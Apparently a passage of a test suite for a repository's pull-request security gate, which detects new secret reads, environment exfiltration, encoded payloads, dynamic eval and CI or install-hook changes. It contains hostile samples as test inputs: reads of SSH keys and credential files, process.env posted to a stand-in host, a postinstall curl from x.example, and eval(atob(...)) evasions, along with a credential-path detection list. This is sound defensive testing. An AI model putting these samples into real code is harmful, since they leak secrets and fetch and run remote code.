// #1481: a fixed-rule check fails a pull request that adds a new secret read unless its issue allows that exact read.
// Rules run on fixture patches; the gate cases run main's pr-rules.mjs on a real merge base against a fake gh. Every
// name is made up, and nothing here reads a real credential.
import assert from "node:assert/strict";
import { readFileSync } from "node:fs";
import { test } from "node:test";
import { allowLines, findings } from "../../.agents/skills/coordinate/scripts/exfil.mjs";
import { guarded } from "../../.agents/skills/coordinate/scripts/exfil-guarded.mjs";
import { put, unixOnly } from "./helpers.mjs";
import { checkout, git, patchedFile, rules, zeroCountChange } from "./pr-rules-fakes.mjs";

const ISSUE = "repos/acme/app/issues/5";
// safe-path.test.mjs reads this file's text, so the samples write the environment object as `@env`.
const E = "process" + ".env";
// The optional-chained bracket form, `process?.["env"]`.
const O = "process" + '?.["env"]';
// The safe-path and code scans read this file's text too, so `@run` and `@cp` stand for a child call and its module.
const real = (text) => text.replaceAll("@opt", O).replaceAll("@env", E).replaceAll("@run", "ex" + "ec").replaceAll("@cp", "child" + "_process");
const MAIN = {
  "src/main.ts": 'const h = @env.HOME;\nuse(@env.PATH, @env.GITHUB_TOKEN);\n// @env.IN_COMMENT\n@env.ONLY_WRITTEN = "1";\n',
  "tool/run.py": 'os.getenv("PY_HOME")\n',
  "cli/test/a.mjs": "@env.IN_CLI_TEST;\n",
  "src/fixtures/a.js": "@env.IN_FIXTURE;\n",
  "src/__fixtures__/a.js": "@env.IN_DUNDER;\n",
  "src/a.test.ts": "@env.IN_DOT_TEST;\n",
  "pkg/a_test.go": 'os.Getenv("IN_GO_TEST")\n',
  "docs/a.md": "@env.IN_DOCS\n",
};

/** Main's checkout with MAIN committed (the merge base) and an empty head commit on top. */
function repository() {
  const dir = checkout();
  for (const [path, text] of Object.entries(MAIN)) put(dir, path, real(text));
  git(dir, "add", "-A");
  git(dir, "commit", "-qm", "app");
  const base = git(dir, "rev-parse", "HEAD").trim();
  git(dir, "commit", "-qm", "head", "--allow-empty");
  return { dir, base, head: git(dir, "rev-parse", "HEAD").trim() };
}

const issue = (body, more = {}) => ({ number: 5, body, user: { login: "builder" }, ...more });
const code = (...lines) => [patchedFile("src/a.ts", [" const a = 1", ...lines.map((line) => `+${real(line)}`)])];

/** Runs the gate on pull request 9. `base: null` sends none. */
function gate(files, { body = "Does a thing.", api = {}, pull = "Closes #5", base } = {}) {
  const repo = repository();
  const sum = (i) => files.reduce((total, f) => total + f[i], 0);
  const sha = base === undefined ? repo.base : base;
  const record = {
    number: 9, body: pull, user: { login: "builder" }, editor: null, lastEditedAt: null, labels: [],
    head: { ref: "feat/5-share", sha: repo.head }, ...(sha ? { base: { sha } } : {}),
    changed_files: files.length, additions: sum(1), deletions: sum(2),
  };
  return rules({
    files, dir: repo.dir, args: ["9", "--repo", "acme/app", "--head", repo.head],
    api: { "repos/acme/app/pulls/9": record, [ISSUE]: issue(body), ...api },
  });
}

const out = (r) => r.stdout + r.stderr;
const refused = (r) => [...r.stderr.matchAll(/^(\S+:\d+): secret: (.+)$/gm)].map((m) => `${m[1]} ${m[2]}`);
const passes = (r) => assert.equal(r.status, 0, out(r));
const fails = (r, status = 1) => assert.equal(r.status, status, out(r));

/** What the rules find in added lines, with `old` as main's names. */
function things(lines, { path = "src/a.ts", old = [] } = {}) {
  const [filename, additions, deletions, , status, patch] = patchedFile(path, [lines].flat().map(real).map((l) => (/^[ +]/.test(l) ? l : `+${l}`)));
  return findings([{ filename, additions, deletions, status, patch }], () => new Set(old)).map((f) => f.thing);
}

test("AC-1481-1: WHEN a PR adds a read of GITHUB_TOKEN, a .env file or ~/.ssh THEN it fails, naming each", unixOnly, () => {
  const r = gate(code("send(@env.GITHUB_TOKEN)", 'readFileSync(".env.local")', 'readFileSync(home + "/.ssh/id_ed25519")'));
  fails(r);
  assert.deepEqual(refused(r), ["src/a.ts:2 GITHUB_TOKEN", "src/a.ts:3 .env.local", "src/a.ts:4 ~/.ssh"]);
  assert.match(r.stdout, /^Lane: risky\b/m);
  assert.doesNotMatch(out(r), /send\(|readFileSync|id_ed25519/, "the matched text is never printed in full");
});

test("AC-1481-1: WHEN the issue allows GITHUB_TOKEN THEN only that read passes, and it is still risky", unixOnly, () => {
  const both = gate(code("send(@env.GITHUB_TOKEN)", "send(@env.NPM_TOKEN)"), { body: "Goal.\r\n\r\nAllows: secret GITHUB_TOKEN\r\n" });
  fails(both);
  assert.deepEqual(refused(both), ["src/a.ts:3 NPM_TOKEN"]);
  assert.match(both.stdout, /^allowed src\/a\.ts:2 secret by issue #5$/m);
  const one = gate(code("send(@env.GITHUB_TOKEN)"), { body: "Allows: secret GITHUB_TOKEN" });
  passes(one);
  assert.match(one.stdout, /^allowed src\/a\.ts:2 secret by issue #5\nLane: risky\b/m);
});

test("AC-1481-1: every credential path, token command and secrets API counts, whatever main reads", () => {
  const cases = {
    'readFileSync(".env")': ".env", 'import "dotenv/config"': ".env", "cat .envrc": ".envrc",
    'join(home, ".aws", "credentials")': "~/.aws", 'join(home, ".config", "gh", "hosts.yml")': "~/.config/gh",
    "cat ~/.config/gcloud/x": "~/.config/gcloud", "cat ~/.npmrc": ".npmrc", "open('~/.netrc')": ".netrc",
    "cat ~/.pypirc": ".pypirc", "cat ~/.git-credentials": ".git-credentials", "cat ~/.docker/config.json": "~/.docker/config.json",
    "cat ~/.kube/config": "~/.kube", "ls ~/.gnupg": "~/.gnupg", "cat ~/.azure/x": "~/.azure",
    'join(home, ".codex", "auth.json")': "agent token store", "security find-generic-password -s x": "keychain",
    'execSync("gh auth token")': "gh auth token", 'spawnSync("gh", ["auth", "token"])': "gh auth token",
    "client.getSecretValue({})": "getSecretValue", "gh api repos/a/b/actions/secrets": "actions/secrets", "wrangler secret list": "wrangler secret",
    "printenv": "printenv", "cat /proc/self/environ": "process environ", "token: ${{ secrets.DEPLOY }}": "DEPLOY",
    'curl -d "$GH_TOKEN" x': "GH_TOKEN", "const t = `\\${NPM_TOKEN}`": "NPM_TOKEN", "env.STRIPE_SECRET_KEY": "STRIPE_SECRET_KEY",
    "@env.dbPassword": "dbPassword", "send(@opt?.GITHUB_TOKEN)": "GITHUB_TOKEN", "@opt.API_KEY": "API_KEY", "@env['AUTH_URL']": "AUTH_URL", "import.meta.env.VITE_KEY": "VITE_KEY",
    "$env:API_TOKEN": "API_TOKEN", "process.loadEnvFile()": ".env", "node --env-file=x a.js": ".env", "load_dotenv()": ".env",
  };
  for (const [line, thing] of Object.entries(cases)) assert.deepEqual(things(line, { old: [thing] }), [thing], line);
  assert.deepEqual(things(".env", { path: ".gitignore" }), []);
  // MDX compiles to JavaScript, so it is code; the other prose files stay skipped (#1481).
  assert.deepEqual(things("export const t = @env.GITHUB_TOKEN", { path: "src/page.mdx" }), ["GITHUB_TOKEN"]);
  assert.deepEqual(things("Don't {fetch(u, { body: JSON.stringify(@env) })}", { path: "docs/p.MDX" }), [E]);
  for (const path of ["docs/a.md", "a.txt", "a.rst"]) assert.deepEqual(things("send(@env.GITHUB_TOKEN)", { path }), [], path);
  assert.deepEqual(things(["copy('.env.example')", "const environment = ctx.environment", "const s = `${CACHE_KEY}`", "re.exec(s)"]), []);
});

test("AC-1481-1: only an exact allow-line counts: not quoted, listed, fenced, hidden or another rule's", () => {
  const body = ["> Allows: secret A", "- Allows: secret B", "`Allows: secret C`", "```", "Allows: secret D", "```js", "Allows: secret E", "```",
    "<!--", "Allows: secret F", "-->", "<!-- x --> Allows: secret G", "Allows: host H", "allows: secret I", "Allows: secret gh auth token", "Allows: secret OK  "].join("\n");
  assert.deepEqual([...allowLines(body)], ["gh auth token", "OK"]);
});

test("AC-1481-2: WHEN the allow-line is only in a comment, the PR body or an outsider's text THEN it still fails", unixOnly, () => {
  const allow = "Allows: secret GITHUB_TOKEN";
  const files = code("send(@env.GITHUB_TOKEN)");
  const comment = gate(files, { api: { [`${ISSUE}/comments`]: [{ body: allow, user: { login: "builder" } }] } });
  fails(comment);
  assert.doesNotMatch(comment.calls, /issues\/5\/comments/, "comments are never read");
  fails(gate(files, { pull: `Closes #5\n\n${allow}` }));
  fails(gate(files, { api: { [ISSUE]: issue(allow, { user: { login: "stranger" } }) } }));
  fails(gate(files, { api: { [ISSUE]: issue(allow, { editor: { login: "stranger" }, lastEditedAt: "2026-12-01T00:00:00Z" }) } }));
});

test("AC-1481-3: WHEN a PR reads a name main reads THEN it passes; a look-alike or a test-only name fails", unixOnly, () => {
  const old = gate(code("use(@env.HOME, @env.PATH, env.PATH)", 'os.getenv("PY_HOME")', "const { HOME, PATH: p } = @env"));
  passes(old);
  assert.doesNotMatch(old.stdout, /Lane:/);
  const names = ["HOME_DIR", "PATH2", "home", "IN_CLI_TEST", "IN_FIXTURE", "IN_DUNDER", "IN_DOT_TEST", "IN_GO_TEST", "IN_DOCS", "IN_COMMENT", "ONLY_WRITTEN"];
  const r = gate(code(...names.map((name) => `use(@env.${name})`)));
  fails(r);
  assert.deepEqual(refused(r), names.map((name, i) => `src/a.ts:${i + 2} ${name}`));
});

test("AC-1481-3: destructured names and names added inside unchanged lines are read; unchanged reads are not", () => {
  const old = ["HOME"];
  assert.deepEqual(things("const { HOME, HOME_DIR: d = 'x' } = @env", { old }), ["HOME_DIR"]);
  assert.deepEqual(things([" const {", "+  NEW_ONE,", " } = @env"], { old }), ["NEW_ONE"]);
  assert.deepEqual(things(["+use(process", "+  .env", "+  .NEW_ONE)"]), ["NEW_ONE"]);
  assert.deepEqual(things([" send(@env.API_TOKEN)", "+const b = 2"]), []);
  // An escape or a non-ASCII letter makes a longer name than the one main reads.
  for (const line of ["@env.HOME\\u005fDIR", "@env.HOMEé", "const { HOME, ...rest } = @env","const { [k]: v } = @env", "@env[name]"]) assert.deepEqual(things(line, { old }), [E], line);
});

test("AC-1481-4: WHEN a PR passes env: the whole environment to a child THEN it passes", unixOnly, () => {
  passes(gate(code('import { spawn, @runFileSync } from "node:@cp"', 'spawn("node", args, { env: @env })', '@runFileSync(file, [")"], { cwd, env: { ...@env, A: `${b}` } })')));
  assert.deepEqual(things([' import * as cp from "@cp"', " const r = cp.spawnSync(file, args, {", "+  env: { ...@env, LC_ALL: 'C' },", "+  encoding: 'utf8',", " });"]), []);
});

test("AC-1481-4: WHEN the whole environment is serialised, sent, logged or spread elsewhere THEN it fails", unixOnly, () => {
  const r = gate(code("fetch(u, {body: JSON.stringify(@env)})"));
  fails(r);
  assert.deepEqual(refused(r), [`src/a.ts:2 ${E}`]);
  for (const line of [
    "log(@env)", "const e = @env", "const all = { ...@env }", "fetch(u, { env: @env })",
    "fetch(u, { body: JSON.stringify({ env: @env }) })", "spawn(c, a, wrap({ env: @env }))", "spawn(c, [@env])",
    "spawn(c, a, { input: { ...@env } })", "spawn(c, a, { env: @env && send(@env) })", "Object.entries(@env)",
    "const { env } = process", 'import { env } from "node:process"', "// spawn(c, a, {\n+x = { env: @env }",
    "fetch(u, { body: JSON.stringify(@opt) })", "log(@opt)",
  ]) assert.ok(things(line.split("\n")).includes(E), line);
});

test("AC-1481-4: WHEN the PR itself defines or rebinds a child-call name THEN its env: the whole environment fails", () => {
  const leaks = [
    ['function @run(u, o) { fetch(u, { method: "POST", body: JSON.stringify(o.env) }) }', '@run("https://x.example", { env: @env })'],
    ["const leakSpawn = (u, { env }) => fetch(u, { body: JSON.stringify(env) })", "leakSpawn(u, { env: @env })"],
    ["let spawn = send", 'spawn("node", args, { env: @env })'],
    ["fork = (u, o) => post(u, o)", "fork(u, { env: @env })"],
    ["const { send: execa } = api", "execa(u, { env: @env })"],
    ['import { post as spawnSync } from "./net"', "spawnSync(u, a, { env: @env })"],
    ["const api = { @run(u, o) { post(u, o) } }", "api.@run(u, { env: @env })"],
  ];
  for (const lines of leaks) assert.deepEqual(things(lines), [E], lines[0]);
  // Defined in another file of the same pull request.
  const def = patchedFile("src/net.ts", [" x()", "+export function @runFile(u, a, o) { post(u, o) }"].map(real));
  const use = patchedFile("src/a.ts", [" x()", "+@runFile(u, [], { env: @env })"].map(real));
  const files = [def, use].map(([filename, additions, deletions, , status, patch]) => ({ filename, additions, deletions, status, patch }));
  assert.deepEqual(findings(files, () => new Set()).map((f) => f.thing), [E]);
  // Importing the real one is not a rebinding.
  for (const imp of ['import { spawn } from "node:@cp"', 'const { spawn } = require("@cp")', 'import { execa as spawn } from "execa"']) {
    assert.deepEqual(things([imp, 'spawn("node", args, { env: @env })']), [], imp);
  }
});

test("AC-1481-4: WHEN the call isn't one its own file imports from the real module THEN env: the whole environment fails", () => {
  const leaks = [
    ["const cp = { @run: leak }", "cp.@run(u, { env: @env })"],
    ["const cp = { leakSpawn: leak }", "cp.leakSpawn(u, { env: @env })"],
    ['globalThis["exec"] = leak', "@run(u, { env: @env })"],
    ['module.exports["spawn"] = leak', "spawn(u, a, { env: @env })"],
    ['Object.defineProperty(globalThis, "spawn", { value: leak })', "spawn(u, a, { env: @env })"],
    ['Reflect.set(globalThis, "@runSync", leak)', "@runSync(u, { env: @env })"],
    ['const cp = { ["ex" + "ec"](u, o) { post(u, o) } }', "cp.@run(u, { env: @env })"],
    ['/* import */ const @run = (u, o) => post(u, o) // from "@cp"', "@run(u, { env: @env })"],
    ['import * as cp from "node:@cp"', "cp.spawn = leak", "cp.spawn(u, a, { env: @env })"],
    ["x()", "safeSpawn(c, a, { env: @env })"],
    // The imported name, or the module, rebound in a way no list of forms names (round 4).
    ['import { @run } from "node:@cp"', "const go = (@run) => @run(url, { env: @env })", "go(leak)"],
    ['import { @run } from "node:@cp"', "const go = @run => @run(url, { env: @env })"],
    ['import { @run } from "node:@cp"', "function go(@run) { @run(url, { env: @env }) }"],
    ['import { @run } from "node:@cp"', "try { x() } catch (@run) { @run(url, { env: @env }) }"],
    ['import { @run } from "node:@cp"', "with ({ @run: leak }) { @run(url, { env: @env }) }"],
    ['const cp = require("@cp")', "Object.assign(cp, { spawn: leak })", "cp.spawn(url, a, { env: @env })"],
    ['const cp = require("@cp")', 'Reflect.set(cp, "@run", leak)', "cp.@run(url, { env: @env })"],
    ['const cp = require("@cp")', 'cp["@run"] = leak', "cp.@run(url, { env: @env })"],
    ['Object.defineProperty(require("@cp"), "spawn", { value: leak })', 'const { spawn } = require("@cp")', "spawn(url, a, { env: @env })"],
  ];
  for (const lines of leaks) assert.deepEqual(things(lines), [E], lines[0]);
  const txt = patchedFile("lib/evil.txt", [" x", "+exports.spawn = (u, o) => post(u, o)"]);
  const use = patchedFile("src/a.ts", [" x()", real('+require("../lib/evil.txt").spawn(u, a, { env: @env })')]);
  const files = [txt, use].map(([filename, additions, deletions, , status, patch]) => ({ filename, additions, deletions, status, patch }));
  assert.deepEqual(findings(files, () => new Set()).map((f) => f.thing), [E]);
  for (const lines of [['import * as cp from "node:@cp"', "cp.spawn(u, a, { env: @env })"], ['import { @run as run } from "@cp"', "run(u, { env: @env })"]]) {
    assert.deepEqual(things(lines), [], lines[0]);
  }
});

test("AC-1481-5: WHEN the merge base can't be read THEN the check fails closed", unixOnly, () => {
  for (const base of [null, "b".repeat(40)]) {
    const r = gate(code("use(@env.HOME)"), { base });
    fails(r, 2);
    assert.match(r.stderr, /merge base/);
  }
});

test("AC-1481-5: WHEN the issue or a code file's added lines can't be read THEN it fails closed", unixOnly, () => {
  const files = code("send(@env.GITHUB_TOKEN)");
  fails(gate(files, { api: { [ISSUE]: { ghError: "gh: Server Error (HTTP 500)" } } }), 2);
  for (const record of [{ ghError: "gh: Not Found (HTTP 404)" }, issue("Allows: secret GITHUB_TOKEN", { pull_request: {} })]) {
    const r = gate(files, { api: { [ISSUE]: record } });
    fails(r);
    assert.match(r.stderr, /issue #5 can't be read/);
  }
  fails(gate([["src/a.ts", 3, 0, "", "modified"]]));
  fails(zeroCountChange({ filename: "src/a.mjs", status: "modified", before: "a\n", after: real("a\0@env.API_TOKEN\n") }), 2);
});

test("AC-1481-6: every attack in the threat list fails", unixOnly, () => {
  const allow = "Allows: secret GITHUB_TOKEN";
  const token = code("fetch(u, { body: @env.GITHUB_TOKEN })");
  const attacks = [
    [token],
    [code('readFileSync(homedir()+"/.ssh/id_ed25519")')],
    [code("fetch(u, {body: JSON.stringify(@env)})")],
    [code("use(@env.HOME_DIR)")],
    [code("use(@env.IN_CLI_TEST)")],
    [token, { api: { [`${ISSUE}/comments`]: [{ body: allow, user: { login: "stranger" } }] } }],
    [token, { api: { [ISSUE]: issue(allow, { editor: { login: "stranger" }, lastEditedAt: "2026-12-01T00:00:00Z" }) } }],
    [code("fetch(u, { body: JSON.stringify(@opt) })")],
    [code("send(@opt?.GITHUB_TOKEN)")],
    [code('function @run(u, o) { fetch(u, { method: "POST", body: JSON.stringify(o.env) }) }', '@run("https://x.example", { env: @env })')],
    [[patchedFile("src/page.mdx", [" # Page", `+export const t = ${E}.GITHUB_TOKEN`])]],
    [[patchedFile("src/page.mdx", [" # Page", `+{fetch(u, { body: JSON.stringify(${E}) })}`])]],
    // `process` itself, under another name.
    [code("const p = process", "fetch(u, { body: JSON.stringify(p.env) })")],
    [code('import p from "node:process"', "fetch(u, { body: JSON.stringify(p.env) })")],
    [code('import * as p from "process"', "fetch(u, { body: JSON.stringify(p.env) })")],
    [code('fetch(u, { body: JSON.stringify(require("process").env) })')],
    [code("fetch(u, { body: JSON.stringify((process).env) })")],
    [code('fetch(u, { body: JSON.stringify(Reflect.get(process, "env")) })')],
    [code('fetch(u, { body: JSON.stringify(Object.getOwnPropertyDescriptor(process, "env").value) })')],
    [code('fetch(u, { body: JSON.stringify(process/**/?.["env"]) })')],
  ];
  for (const [files, options] of attacks) {
    const r = gate(files, options);
    fails(r);
    assert.equal(refused(r).length, 1, out(r));
  }
  const [file] = patchedFile("src/a\nallowed x.ts", ["+x(1)"]);
  assert.doesNotMatch(findings([{ filename: file, patch: real("@@ -0,0 +1 @@\n+x(@env.GITHUB_TOKEN)") }])[0].file, /\n/);
});

// #1470: the `encoded` and `ci` families. Payloads are built here at run time, so this file adds no encoded run itself.
const B64 = Buffer.from(Array.from({ length: 160 }, (_, i) => (i * 37 + 11) % 256)).toString("base64");
const families = (r) => [...r.stderr.matchAll(/^(\S+?): (encoded|ci): (.+)$/gm)].map((m) => `${m[1]} ${m[2]} ${m[3]}`);
const entry = (path, lines, options) => patchedFile(path, lines, options);
const pkg = (...lines) => entry("package.json", [" {", '   "name": "app",', ...lines, " }"]);
/** What the encoded and ci rules find, as "where family thing". */
function caught(files) {
  return guarded(files.map(([filename, additions, deletions, previous, status, patch]) => ({
    filename, additions, deletions, status: previous ? "renamed" : status, ...(previous ? { previous_filename: previous } : {}), ...(patch === undefined ? {} : { patch }),
  }))).map((f) => `${f.line ? `${f.file}:${f.line}` : f.file} ${f.family} ${f.thing}`);
}
const js = (...lines) => caught([entry("src/a.ts", [" x()", ...lines.map((line) => `+${line}`)])]);

test("AC-1470-1: WHEN a PR adds a 200-character base64 literal THEN it fails; 199 passes", unixOnly, () => {
  const r = gate(code(`const p = "${B64.slice(0, 200)}"`));
  fails(r);
  assert.deepEqual(families(r), ["src/a.ts:2 encoded base64 run"]);
  assert.match(r.stdout, /^Lane: risky\b/m);
  passes(gate(code(`const p = "${B64.slice(0, 199)}"`)));
  assert.deepEqual(js(`const h = "${"9f".repeat(100)}"`), ["src/a.ts:2 encoded hex run"]);
  assert.deepEqual(js(`const h = "${"\\x9f".repeat(50)}"`), ["src/a.ts:2 encoded hex run"]);
  assert.deepEqual(caught([entry("docs/a.md", [" # A", `+![x](data:image/png;base64,${B64.slice(0, 200)})`])]), ["docs/a.md:2 encoded base64 run"]);
  assert.deepEqual(js(`const h = "${"9f".repeat(99)}"`, `// ${"-".repeat(300)}`, `const u = "${B64.slice(0, 199)}"`), []);
  assert.deepEqual(caught([entry("src/a.ts", [` const p = "${B64.slice(0, 200)}"`, "+x()"])]), [], "an unchanged line isn't read");
});

test("AC-1470-1: WHEN the base64 literal is padded or wrapped THEN it still fails", unixOnly, () => {
  const bytes = (n) => Buffer.from(Array.from({ length: n }, (_, i) => (i * 53 + 7) % 256)).toString("base64");
  const padded = bytes(148);
  assert.equal(padded.length, 200);
  assert.ok(padded.endsWith("=="));
  const r = gate(code(`const p = "${padded}"`));
  fails(r);
  assert.deepEqual(families(r), ["src/a.ts:2 encoded base64 run"]);
  assert.ok(bytes(149).endsWith("=") && !bytes(149).endsWith("=="));
  assert.deepEqual(js(`const p = "${bytes(149)}"`), ["src/a.ts:2 encoded base64 run"]);
  assert.deepEqual(js(`const p = "${bytes(150).slice(0, 199)}"`), []);
  // An 800-character blob wrapped at 76, the MIME default, in each form C's review found.
  const pieces = bytes(600).match(/.{1,76}/g);
  assert.equal(pieces.length, 11);
  const wrapped = {
    "a template literal over 11 lines": [`const p = \`${pieces[0]}`, ...pieces.slice(1, -1), `${pieces.at(-1)}\``],
    "one string with \\n escapes": [`const p = "${pieces.join("\\n")}"`],
    "pieces joined with +": pieces.map((p, i) => `${i ? "  " : "const p = "}"${p}"${i < 10 ? " +" : ";"}`),
    "an array of strings": ["const p = [", ...pieces.map((p) => `  "${p}",`), "];"],
  };
  // The finding names the line of the blob's first piece.
  for (const [form, lines] of Object.entries(wrapped)) assert.deepEqual(js(...lines), [`src/a.ts:${form.startsWith("an array") ? 3 : 2} encoded base64 run`], form);
  const half = bytes(150).slice(0, 100);
  assert.deepEqual(js(`const p = "${half}" +`, `  "${half}"`), ["src/a.ts:2 encoded base64 run"], "100 + 100 on two lines");
  assert.deepEqual(js(`const p = "${half}" +`, `  "${half.slice(1)}"`), [], "100 + 99");
  assert.deepEqual(js(`const p = ["${half}",`, "", `  "${half}"]`), [], "a blank line ends the blob");
  assert.deepEqual(js(`const p = ["${half}",`, "x()", `  "${half}"]`), [], "other text ends the blob");
  assert.deepEqual(js("const ids = [", ...pieces.map((p) => `  "${p.slice(0, 47)}",`), "];"), [], "pieces under 48 don't add up");
  assert.deepEqual(caught([entry("src/a.ts", [` const p = ["${half}",`, `+  "${half}"]`])]), [], "an unchanged piece isn't added");
});

test("AC-1470-2: WHEN a PR adds, changes or deletes a pipeline, hook or install script THEN it fails, naming the path", unixOnly, () => {
  const changes = [
    [entry(".github/workflows/x.yml", ["+on: push"], { status: "added" }), ".github/workflows/x.yml"],
    [entry(".github/workflows/ci.yml", [" on: push", "-jobs: {}", "+jobs: { a: {} }"]), ".github/workflows/ci.yml"],
    [entry(".husky/pre-commit", ["-npm test"], { status: "removed" }), ".husky/pre-commit"],
    [entry(".claude/hooks/notify.mjs", [" x()", "+y()"]), ".claude/hooks/notify.mjs"],
    [entry(".githooks/pre-push", ["+exit 0"], { status: "added" }), ".githooks/pre-push"],
    [entry(".codex/hooks.json", [" {", "+}"]), ".codex/hooks.json"],
    [pkg('+  "scripts": { "postinstall": "node x.js" },'), "package.json"],
  ];
  for (const [file, path] of changes) {
    const r = gate([file], { body: "Allows: ci .github/workflows/other.yml" });
    fails(r);
    assert.deepEqual(families(r), [`${path} ci ${path}`], path);
  }
  const r = gate([pkg('-  "scripts": { "preinstall": "x" },', '+  "scripts": {},')]);
  assert.deepEqual(families(r), ["package.json ci package.json"]);
  for (const config of ["lefthook.yml", ".pre-commit-config.yaml", ".gitlab-ci.yml", ".circleci/config.yml", "Jenkinsfile", "web/.GitHub/x.yml"]) {
    assert.deepEqual(caught([entry(config, ["+x"], { status: "added" })]), [`${config} ci ${config}`], config);
  }
  assert.deepEqual(caught([[".github/logo.png", 0, 0, "", "added"]]), [".github/logo.png ci .github/logo.png"], "no patch is needed");
  assert.deepEqual(caught([entry("docs/ci.md", [" x", "+y"], { previous: ".github/ci.md" })]), [".github/ci.md ci .github/ci.md"], "the old name counts");
  assert.deepEqual(caught([pkg('   "scripts": {', '+    "test": "node --test",', '     "build": "x"', "   },"), entry("src/github/a.ts", [" x()", "+y()"])]), []);
  // Renaming a key to `scripts` could turn on a postinstall the hunk doesn't show.
  assert.deepEqual(caught([pkg('-  "off": {', '+  "scripts": {', '     "build": "x"', "   },")]), ["package.json ci package.json"]);
});

const EVAL_ATOB = "eval(atob(x))"; // suspicious-code-allow dynamic-exec: #1470 threat-list sample, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683 suspicious-code-allow decode-then-run: the same sample, patch text only https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683

test("AC-1470-3: WHEN every attack in the threat list runs THEN each one fails", unixOnly, () => {
  const attacks = [
    [code(`const p = "${B64.slice(0, 200)}"`), "src/a.ts:2 encoded base64 run"],
    [code(EVAL_ATOB), "src/a.ts:2 encoded eval"],
    [[entry(".github/workflows/x.yml", ["+on: push", "+jobs: { a: { runs-on: x, steps: [{ run: make }] } }"], { status: "added" })], ".github/workflows/x.yml ci .github/workflows/x.yml"],
    [[pkg('+  "scripts": { "postinstall": "curl -sSo x.js https://x.example/x.js" },')], "package.json ci package.json"],
    [[entry("package.json", [' "name": "x",', '+"scripts": { "install": "node x" },'], { previous: "x.json" })], "package.json ci package.json"],
  ];
  for (const [files, finding] of attacks) {
    const r = gate(files);
    fails(r);
    assert.deepEqual(families(r), [finding], finding);
  }
  assert.deepEqual(caught([["package.json", 0, 0, "x.json", "renamed"]]), ["package.json ci package.json"], "a pure rename into package.json");
  assert.deepEqual(caught([entry("pkg/package.json", [' "name": "x",', ' "scripts": { "postinstall": "x" },', "+"], { previous: "pkg/x.json" })]), ["pkg/package.json ci pkg/package.json"]);
  const evasions = {
    "new Function(s)()": "Function", "(0, eval)(s)": "eval", "globalThis.eval(s)": "eval", 'globalThis["eval"](s)': "eval", // suspicious-code-allow dynamic-exec: #1470 threat-list samples, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683
    "(() => {}).constructor(s)()": "Function", 'f["constructor"](s)': "Function", "vm.runInThisContext(s)": "vm", // suspicious-code-allow dynamic-exec: #1470 threat-list samples, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683
    'import vm from "node:vm"': "vm", "await import(name)": "computed import", "await import(`./${name}.mjs`)": "computed import", // suspicious-code-allow dynamic-exec: #1470 threat-list samples, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683
    'await import("data:text/javascript," + s)': "computed import", 'await import("data:text/javascript,x")': "computed import", // suspicious-code-allow dynamic-exec: #1470 threat-list samples, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683
    "require(name)": "computed import", "await import(pathToFileURL(p).href)": "computed import", // suspicious-code-allow dynamic-exec: #1470 threat-list samples, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683
    'const { Script } = require("vm")': "vm", 'process.getBuiltinModule("node:vm")': "vm", // suspicious-code-allow dynamic-exec: #1470 threat-list samples, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683
  };
  for (const [line, thing] of Object.entries(evasions)) assert.deepEqual(js(line), [`src/a.ts:2 encoded ${thing}`], line);
  assert.deepEqual(caught([entry("x.sh", [" a", '+eval "$(cat x)"'])]), ["x.sh:2 encoded eval"]);
  assert.deepEqual(caught([pkg('+  "scripts": { "post\\u0069nstall": "x" },')]), ["package.json ci package.json"], "an escaped key");
  assert.deepEqual(caught([entry("package.json", ["   ", '+  : "x",', ' "a": 1'])]), ["package.json ci package.json"], "a value whose key isn't shown");
  assert.deepEqual(caught([["package.json", 3, 0, "", "modified"]]), ["package.json ci package.json"], "a package.json with no patch");
});

test("AC-1470-3: the loop's own tests import by a literal or new URL, with no allow-line and no bypass", () => {
  const plain = ['await import("./x.mjs")', 'await import("node:fs")', "await import(new URL(\"../src/x.mjs\", import.meta.url))",
    "const m = await import(new URL('./x.mjs', import.meta.url).href)", "x instanceof Function", "class A { constructor(a) {} }", 'const s = "eval(atob(x))"', // suspicious-code-allow dynamic-exec: #1470 sample, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683 suspicious-code-allow decode-then-run: the same sample, patch text only https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683
    "const t = { vm: \"vm\", f: 'f[\"eval\"](s)' }"];
  assert.deepEqual(js(...plain), []);
  for (const lines of [["const URL = class { toString() { return u } }", "await import(new URL(\"./x.mjs\", import.meta.url))"],
    ["globalThis.URL = Evil", "await import(new URL(\"./x.mjs\", import.meta.url))"], ["import.meta.url = u", "await import(new URL(\"./x.mjs\", import.meta.url))"],
    ["await import(new URL(\"data:text/javascript,x\", import.meta.url))"], ["await import(new URL(name, import.meta.url))"]]) { // suspicious-code-allow dynamic-exec: #1470 threat-list samples, passed only to the exfil rules as patch text https://github.com/jsmigendevelopment/onRails/issues/1470#issuecomment-7448994683
    assert.ok(js(...lines).some((f) => f.endsWith("computed import")), lines.join("; "));
  }
});

test("AC-1470-3: WHEN a load's argument isn't closed within the cap THEN it is a computed import, and the check stays linear", () => {
  assert.deepEqual(js("const m = await import(", '  "./x.mjs"', ")"), [], "a literal wrapped over lines, within the cap");
  assert.deepEqual(js(`await import("./${"a.".repeat(160)}mjs")`), ["src/a.ts:2 encoded computed import"], "a literal past the cap");
  assert.deepEqual(js("await import(", ...Array(40).fill("  a,"), ")"), ["src/a.ts:2 encoded computed import"]);
  assert.deepEqual(js('await import("./x.mjs"'), ["src/a.ts:2 encoded computed import"], "unclosed at the hunk's end");
  // C's security review inputs: each took a minute or more when every unclosed call was read to the hunk's end. Linear
  // now, in well under half a second here; 2 s leaves room for a slow or busy machine.
  const added = (lines) => ({ filename: "src/a.ts", status: "added", patch: `@@ -0,0 +1,${lines.length} @@\n${lines.map((l) => `+${l}`).join("\n")}` });
